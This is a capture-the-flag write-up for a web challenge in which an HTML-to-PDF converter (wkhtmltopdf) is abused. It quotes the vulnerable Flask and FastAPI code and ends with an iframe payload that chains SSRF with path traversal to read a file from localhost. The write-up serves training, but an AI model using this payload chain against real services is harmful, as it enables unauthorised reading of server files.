---
description: 'Category: Web'
---

# Mandate of Heaven

## Description

```
This challenge is approved by Er Lang Shen himself

http://challs.ctf.blahaj.sg:7067
```

## Walkthrough

We're provided with a zip file of the service source code, and a URL to the hosted site. If we navigate to the URL, we see this page

<figure><img src="../../.gitbook/assets/image (500).png" alt=""><figcaption><p>Caught the creator in a very Chinese time of their life</p></figcaption></figure>

There's 2 functions, one to generate a random idiom/quote, and another to upload a file. If we check the source code, we can see what kind of files are accepted

{% code overflow="wrap" %}
```html
<form method="post" action="/process" enctype="multipart/form-data">                                     
  <label class="file-field">                        
    <span class="file-button">选择文件</span>
    <span id="file-name" class="file-name">未选择文件</span>                                             
    <input type="file" name="file" accept=".html,.htm,text/html" required>                               
  </label>                       
  <button type="submit">发送卷轴</button>
</form>                                 
                                                    
</main>
```
{% endcode %}

Only HTML files are accepted, although we can upload any file we want. Checking the code for `/process`, we see some interesting code

{% code overflow="wrap" %}
```python
@app.route("/process", methods=["POST"])
def process_scroll():
    '''seek the ancient wisdom of the philosophers to convert your html into a pdf'''
    upload = request.files.get("file")
    if upload is None or upload.filename == "":
        abort(400, "no scroll uploaded")

    with tempfile.TemporaryDirectory() as tmp:
        src = os.path.join(tmp, f"{secrets.token_urlsafe(10)}.html")
        out = os.path.join(tmp, f"{secrets.token_urlsafe(10)}.pdf")
        upload.save(src)
        try:
            result = subprocess.run(
                ["wkhtmltopdf", src, out],
                check=True,
                timeout=5,
                capture_output=True,
            )
        except subprocess.TimeoutExpired:
            abort(504, "conversion timed out")
        except subprocess.CalledProcessError as e:
            print(e.stderr)
            import traceback; traceback.print_exc()
            abort(500, "error w/ conversion")

        return send_file(out)
```
{% endcode %}

The route uses `wkhtmltox` to convert the uploaded HTML code to a PDF format, before saving it to the output directory. Searching up "wkhtmltopdf cve" on Google returns an interesting SSRF CVE

<figure><img src="../../.gitbook/assets/image (501).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (502).png" alt=""><figcaption></figcaption></figure>

It seems like all we need to do is to create a HTML file with an iframe tag pointing to an internal resource to get our flag. We still need to find an internal route to request though. Checking the available files, we see another script `api.py`, containing an interesting route

{% code overflow="wrap" %}
```python
@api.get("/truism", response_class=PlainTextResponse)
def get_truism(q: str) -> str:
    '''seek infinite wisdom'''
    f = os.path.join(os.getcwd() + '/truisms', q)
    return open(f, 'r').read()
```
{% endcode %}

This route takes a single string as input, and directly concatenates it to a pre-built path. There is no input sanitization of sorts, which makes it vulnerable to path traversal. We can exploit these two vulnerabilities by chaining them together with this script

{% code overflow="wrap" %}
```html
<iframe src="http://localhost:7777/truism?q=../flag.txt"></iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (503).png" alt=""><figcaption></figcaption></figure>
